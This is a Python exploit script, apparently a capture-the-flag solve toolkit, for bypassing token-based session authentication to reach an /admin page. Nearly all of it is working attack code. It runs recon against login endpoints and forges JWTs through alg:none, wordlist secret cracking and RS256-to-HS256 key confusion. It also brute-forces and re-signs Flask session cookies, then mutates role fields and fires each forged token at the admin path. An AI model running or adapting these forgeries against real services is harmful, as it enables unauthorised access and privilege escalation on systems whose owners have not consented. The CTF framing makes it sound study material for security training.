#!/usr/bin/env python3
# TokenTote (ctf7) — token-session exploit toolkit.
# Static analysis of reliquary.apk showed it to be a decoy (no web/token/admin
# strings at all). The vulnerability is in the server's token-based session layer.
# YOU run this against your own instance. It prints whatever /admin returns.
#
# Stdlib only. Usage examples at the bottom (run with:  python3 -I solve.py ...).

import sys, json, base64, hmac, hashlib, urllib.request, urllib.parse, urllib.error, ssl, re

# -------- low-level http (no external deps) --------
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

def http(method, url, headers=None, data=None, cookie=None):
    headers = dict(headers or {})
    if cookie:
        headers["Cookie"] = cookie
    body = None
    if data is not None:
        if isinstance(data, (dict,)):
            body = urllib.parse.urlencode(data).encode()
            headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
        elif isinstance(data, (bytes,)):
            body = data
        else:  # treat as json string
            body = data.encode()
            headers.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=body, method=method, headers=headers)
    try:
        r = urllib.request.urlopen(req, context=CTX, timeout=15)
        return r.status, dict(r.headers), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", "replace")

# -------- base64url helpers --------
def b64u_dec(s):
    s = s.encode() if isinstance(s, str) else s
    return base64.urlsafe_b64decode(s + b"=" * (-len(s) % 4))

def b64u_enc(b):
    b = b.encode() if isinstance(b, str) else b
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

# -------- "seal" family detection --------
# The challenge hint ("find the seal") = identify the token's integrity seal.
def seal_family(tok):
    if tok.startswith("Fe26.2"):
        return "iron"      # @hapi/iron / iron-session (Node.js) AEAD-"sealed" token
    parts = tok.split(".")
    if len(parts) == 3:
        try:
            json.loads(b64u_dec(parts[0])); json.loads(b64u_dec(parts[1]))
            return "jwt"
        except Exception:
            pass
        p0 = tok[1:].split(".")[0] if tok.startswith(".") else parts[0]
        try:
            raw = b64u_dec(p0)
            if tok.startswith("."):
                import zlib; raw = zlib.decompress(raw)
            json.loads(raw)
            return "flask"   # itsdangerous TimestampSigner session cookie
        except Exception:
            pass
    if "." in tok or ":" in tok:
        return "signed"      # generic <data><sep><sig>
    try:
        json.loads(b64u_dec(tok)); return "bare"   # unsigned base64(json): NO seal at all
    except Exception:
        return "opaque"

# -------- Flask / itsdangerous (correct impl, testable offline) --------
def _id_derive_key(secret, salt=b"cookie-session"):
    return hmac.new(secret.encode() if isinstance(secret,str) else secret, salt, hashlib.sha1).digest()

def flask_crack(tok, wordlist):
    """recover Flask SECRET_KEY by verifying the sig; returns secret or None."""
    try:
        payload_b64, ts_b64, sig_b64 = tok.rsplit(".", 2)
    except ValueError:
        return None
    value = (payload_b64 + "." + ts_b64).encode()
    want = b64u_dec(sig_b64)
    for w in wordlist:
        key = _id_derive_key(w)
        if hmac.compare_digest(hmac.new(key, value, hashlib.sha1).digest(), want):
            return w
    return None

def flask_sign(payload_dict, secret):
    """re-sign a Flask session cookie with a known SECRET_KEY (fresh timestamp)."""
    import zlib, struct, time
    data = json.dumps(payload_dict, separators=(",",":"), sort_keys=True).encode()
    comp = zlib.compress(data)
    compressed = len(comp) < len(data)
    if compressed: data = comp
    payload_b64 = ("." if compressed else "") + b64u_enc(data)
    ts = int(time.time())
    ts_bytes = ts.to_bytes((ts.bit_length()+7)//8, "big")
    ts_b64 = b64u_enc(ts_bytes)
    value = (payload_b64 + "." + ts_b64).encode()
    sig = b64u_enc(hmac.new(_id_derive_key(secret), value, hashlib.sha1).digest())
    return payload_b64 + "." + ts_b64 + "." + sig

# -------- token discovery / classification --------
TOKEN_KEYS = ("token","access_token","jwt","session","sid","auth","id_token","sess")

def find_tokens(status, headers, text):
    found = {}
    # Set-Cookie
    for k, v in headers.items():
        if k.lower() == "set-cookie":
            for part in v.split(";")[0:1]:
                if "=" in part:
                    name, val = part.split("=", 1)
                    found[f"cookie:{name.strip()}"] = val.strip()
    # JSON body
    try:
        j = json.loads(text)
        def walk(o, path=""):
            if isinstance(o, dict):
                for k, val in o.items():
                    if isinstance(val, str) and (k.lower() in TOKEN_KEYS or val.count(".") == 2):
                        found[f"json:{path}{k}"] = val
                    walk(val, path + k + ".")
            elif isinstance(o, list):
                for i, val in enumerate(o): walk(val, f"{path}{i}.")
        walk(j)
    except Exception:
        pass
    # Authorization echoed, or raw jwt in text
    for m in re.findall(r"[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]*", text):
        found[f"body-jwt"] = m
    return found

def classify(tok):
    parts = tok.split(".")
    if len(parts) == 3:
        try:
            h = json.loads(b64u_dec(parts[0])); p = json.loads(b64u_dec(parts[1]))
            return "jwt", (h, p, parts[2])
        except Exception:
            pass
    # custom: maybe base64(json) or base64(json).sig  or  json:hmac etc
    for sep in (".", ":", "|", "~"):
        if sep in tok:
            head = tok.split(sep)[0]
            try:
                return "custom-sep", (json.loads(b64u_dec(head)), tok.split(sep))
            except Exception:
                try:
                    return "custom-sep", (json.loads(b64u_dec(urllib.parse.unquote(head))), tok.split(sep))
                except Exception:
                    pass
    try:
        return "b64json", (json.loads(b64u_dec(tok)), None)
    except Exception:
        pass
    try:
        return "b64json", (json.loads(b64u_dec(urllib.parse.unquote(tok))), None)
    except Exception:
        pass
    return "opaque", (tok, None)

# role fields worth flipping, with values to try
ROLE_MUTATIONS = [
    ("role", "staff"), ("role", "admin"), ("role", "administrator"),
    ("is_staff", True), ("is_admin", True), ("admin", True), ("staff", True),
    ("isStaff", True), ("isAdmin", True), ("user", "admin"), ("username", "admin"),
    ("scope", "staff"), ("scope", "admin"), ("type", "staff"), ("priv", "admin"),
    ("group", "staff"), ("level", 99),
]

def mutate_payload(p):
    """yield (label, mutated_payload_dict) for each plausible privilege escalation."""
    for k, v in ROLE_MUTATIONS:
        q = dict(p); q[k] = v
        yield f"{k}={v}", q
    # also: flip any existing boolean-ish/role-ish field to the privileged value
    for k, v in list(p.items()):
        lk = k.lower()
        if "admin" in lk or "staff" in lk or lk in ("role","scope","type","priv","group","is_admin"):
            q = dict(p)
            q[k] = True if isinstance(v, bool) else ("staff" if "staff" in lk else "admin")
            yield f"flip {k}", q

# -------- JWT forgery strategies --------
def jwt_build(header, payload, sig=""):
    return b64u_enc(json.dumps(header, separators=(",",":"))) + "." + \
           b64u_enc(json.dumps(payload, separators=(",",":"))) + "." + sig

def jwt_hs(header, payload, secret):
    h = dict(header); h["alg"] = "HS256"
    signing = b64u_enc(json.dumps(h, separators=(",",":"))) + "." + \
              b64u_enc(json.dumps(payload, separators=(",",":")))
    sig = b64u_enc(hmac.new(secret.encode() if isinstance(secret,str) else secret,
                            signing.encode(), hashlib.sha256).digest())
    return signing + "." + sig

def gen_jwt_forgeries(header, payload, secret=None, pubkey_pem=None):
    out = []
    for label, p in mutate_payload(payload):
        # alg:none (several casings) + empty sig
        for alg in ("none","None","NONE","nOnE"):
            h = dict(header); h["alg"] = alg
            out.append((f"alg:{alg} | {label}", jwt_build(h, p, "")))
        # HS256 with a known/guessed secret
        if secret is not None:
            out.append((f"HS256 secret={secret!r} | {label}", jwt_hs(header, p, secret)))
        # RS256->HS256 confusion: HMAC the token using the RSA public key bytes as the secret
        if pubkey_pem is not None:
            out.append((f"RS256->HS256 confusion | {label}", jwt_hs(header, p, pubkey_pem)))
        # keep original signature but tamper payload (works if server never verifies)
        out.append((f"payload-tamper, orig sig | {label}",
                    jwt_build(header, p, header.get("_origsig",""))))
    return out

HS_WORDLIST = ["secret","password","changeme","key","jwt","tokentote","admin","guest",
               "supersecret","secretkey","your-256-bit-secret","token","s3cr3t","audit",
               "tote","boutique","session","ctf","flag","test","dev","hmac","signature"]

def crack_hs(tok, wordlist):
    parts = tok.split(".")
    signing = parts[0] + "." + parts[1]
    want = parts[2]
    for w in wordlist:
        sig = b64u_enc(hmac.new(w.encode(), signing.encode(), hashlib.sha256).digest())
        if hmac.compare_digest(sig, want):
            return w
    return None

# -------- custom/base64-json forgery --------
def gen_custom_forgeries(kind, parsed, raw):
    """kind in {custom-sep,b64json}; parsed=(payload_dict, parts_or_none)."""
    payload, parts = parsed
    out = []
    for label, p in mutate_payload(payload):
        newhead = b64u_enc(json.dumps(p, separators=(",",":")))
        if kind == "b64json":
            out.append((f"b64json | {label}", newhead))             # unsigned custom token
        else:  # custom-sep: keep the original signature/other parts, swap only the body
            sep = raw if False else None
            # reconstruct with each common separator, reusing trailing parts verbatim
            for s in (".", ":", "|", "~"):
                if s in raw_token_global:
                    tail = raw_token_global.split(s)[1:]
                    out.append((f"custom '{s}' keep-sig | {label}", s.join([newhead]+tail)))
    return out

raw_token_global = ""

# -------- driver --------
def recon(base):
    print(f"[*] recon on {base}")
    print("[*] GET /"); s,h,t = http("GET", base); print("   ", s, {k:h[k] for k in h if k.lower() in ('set-cookie','server','content-type')})
    paths = ["/login","/api/login","/api/auth/login","/auth/login","/session","/api/session",
             "/signin","/api/signin","/token","/api/token","/user/login"]
    creds_variants = [
        ('{"username":"guest","password":"guest"}', "application/json"),
        ('{"user":"guest","pass":"guest"}', "application/json"),
        ({"username":"guest","password":"guest"}, None),
    ]
    results = {}
    for path in paths:
        for data, ct in creds_variants:
            hdr = {"Content-Type": ct} if ct else {}
            s,h,t = http("POST", base+path, headers=hdr, data=data)
            if s in (200,201,204,302) or "set-cookie" in {k.lower() for k in h} or '"' in t:
                toks = find_tokens(s,h,t)
                print(f"[+] POST {path} ({'json' if ct else 'form'}) -> {s}")
                if toks:
                    for name,val in toks.items():
                        print(f"      token {name} = {val[:80]}{'...' if len(val)>80 else ''}")
                        results[name]=val
                else:
                    print(f"      body: {t[:160]}")
    return results

def analyze(tok):
    global raw_token_global
    raw_token_global = tok
    fam = seal_family(tok)
    SEALNOTE = {
        "jwt":   "JWT — seal = HS/RS signature (try alg:none, weak-secret, RS->HS confusion)",
        "flask": "Flask itsdangerous session — seal = HMAC-SHA1 over SECRET_KEY (crack + re-sign)",
        "iron":  "@hapi/iron / iron-session (Node.js) — seal = AEAD; forge needs the password",
        "signed":"generic <data><sep><sig> — seal may be unverified on /admin; tamper + replay sig",
        "bare":  "base64(json) with NO seal — just flip the role field and re-encode",
        "opaque":"opaque/encrypted — inspect responses; maybe type-confusion or ID enumeration",
    }
    print(f"[*] seal family: {fam}  —  {SEALNOTE.get(fam,'')}")
    kind, parsed = classify(tok)
    print(f"[*] token class: {kind}")
    if kind == "jwt":
        h,p,sig = parsed
        print("    header :", json.dumps(h))
        print("    payload:", json.dumps(p))
        print("    sig    :", sig[:24], f"({'present' if sig else 'EMPTY'})")
    else:
        payload, parts = parsed
        print("    decoded:", json.dumps(payload) if isinstance(payload,(dict,list)) else repr(payload))
        if parts: print("    parts  :", parts)
    return kind, parsed

def attack(base, tok, admin_path="/admin", secret=None, pubkey_pem=None):
    global raw_token_global
    raw_token_global = tok
    fam = seal_family(tok)
    kind, parsed = analyze(tok)
    forgeries = []
    if fam == "flask":
        try:
            payload_b64, ts_b64, _ = tok.rsplit(".", 2)
            raw = b64u_dec(tok[1:].split(".")[0] if tok.startswith(".") else payload_b64)
            if tok.startswith("."):
                import zlib; raw = zlib.decompress(raw)
            p = json.loads(raw)
        except Exception as e:
            print("[!] could not parse flask payload:", e); return
        sec = secret or flask_crack(tok, HS_WORDLIST)
        if not sec:
            print("[!] SECRET_KEY not in built-in list. Crack it:\n"
                  "    python3 -I solve.py crack-flask <TOKEN> /path/to/wordlist\n"
                  "    (or: flask-unsign --unsign --wordlist rockyou.txt --cookie '<TOKEN>')")
            return
        print(f"[+] Flask SECRET_KEY = {sec!r}")
        for label, pp in mutate_payload(p):
            forgeries.append((f"flask re-sign | {label}", flask_sign(pp, sec)))
    elif fam == "iron":
        print("[!] @hapi/iron 'Fe26.2' sealed token. Forging needs the seal password.\n"
              "    - Check the APK/source/env for a hardcoded or default iron password.\n"
              "    - If you have it:  node -e \"require('@hapi/iron').seal({role:'admin'},PW,require('@hapi/iron').defaults).then(console.log)\"\n"
              "    - Also test whether /admin even re-unseals, or trusts a second unsigned cookie/header.")
        return
    elif kind == "jwt":
        h,p,sig = parsed; h["_origsig"]=sig
        # auto-crack a short HS256 wordlist if no secret supplied
        if secret is None:
            cracked = crack_hs(tok, HS_WORDLIST)
            if cracked: print(f"[+] HS256 secret cracked from wordlist: {cracked!r}"); secret=cracked
        forgeries = gen_jwt_forgeries(h, p, secret=secret, pubkey_pem=pubkey_pem)
    elif kind in ("custom-sep","b64json"):
        forgeries = gen_custom_forgeries(kind, parsed, tok)
    else:
        print("[!] opaque token — inspect server responses manually; "
              "try sequential IDs, length extension, or server-side type confusion.")
        return

    print(f"[*] trying {len(forgeries)} forged tokens against {admin_path} "
          f"(as cookie AND bearer)")
    # figure out how the original token was carried: cookie name if any
    cookie_name = None
    if tok == raw_token_global and ":" not in tok:
        pass
    for label, forged in forgeries:
        for carrier in ("cookie","bearer"):
            if carrier=="cookie":
                # try common cookie names
                for cn in ("session","token","sid","auth","sess"):
                    s,h,t = http("GET", base+admin_path, cookie=f"{cn}={forged}")
                    _report(label+f" [cookie {cn}]", s, t)
            else:
                s,h,t = http("GET", base+admin_path,
                             headers={"Authorization": f"Bearer {forged}"})
                _report(label+" [bearer]", s, t)

def _report(label, s, t):
    hit = ("ctf7{" in t) or (s==200 and "denied" not in t.lower() and "unauth" not in t.lower()
                             and "forbidden" not in t.lower() and len(t) > 0)
    tag = "  <-- CHECK THIS" if hit else ""
    if s != 401 and s != 403:
        snippet = t[:120].replace("\n"," ")
        print(f"    [{s}] {label}: {snippet}{tag}")

if __name__ == "__main__":
    args = sys.argv[1:]
    if not args:
        print(__doc__ or ""); print("""
commands:
  recon   BASE                         discover login endpoint + capture guest token
  analyze TOKEN                        decode/classify a token
  crack   TOKEN [WORDLIST_FILE]        brute HS256 secret
  attack  BASE TOKEN [ADMIN_PATH] [--secret S] [--pub pubkey.pem]
                                       forge + fire every strategy at /admin
examples:
  python3 -I solve.py recon http://localhost:8080
  python3 -I solve.py analyze eyJ...
  python3 -I solve.py attack http://localhost:8080 eyJ... /admin
""")
        sys.exit(0)
    cmd = args[0]
    if cmd == "recon":
        recon(args[1].rstrip("/"))
    elif cmd == "analyze":
        analyze(args[1])
    elif cmd == "crack":
        wl = HS_WORDLIST
        if len(args) > 2:
            wl = [l.strip() for l in open(args[2], encoding="utf-8", errors="ignore")]
        got = crack_hs(args[1], wl)
        print("secret =", repr(got) if got else "NOT FOUND (try a bigger wordlist / hashcat -m 16500)")
    elif cmd == "crack-flask":
        wl = HS_WORDLIST
        if len(args) > 2:
            wl = [l.strip() for l in open(args[2], encoding="utf-8", errors="ignore")]
        got = flask_crack(args[1], wl)
        print("SECRET_KEY =", repr(got) if got else "NOT FOUND (try rockyou / flask-unsign)")
    elif cmd == "attack":
        base = args[1].rstrip("/"); tok = args[2]
        admin = "/admin"; secret=None; pub=None
        rest = args[3:]
        i=0
        while i < len(rest):
            if rest[i]=="--secret": secret=rest[i+1]; i+=2
            elif rest[i]=="--pub": pub=open(rest[i+1]).read(); i+=2
            else: admin=rest[i]; i+=1
        attack(base, tok, admin, secret=secret, pubkey_pem=pub)
    else:
        print("unknown command:", cmd)
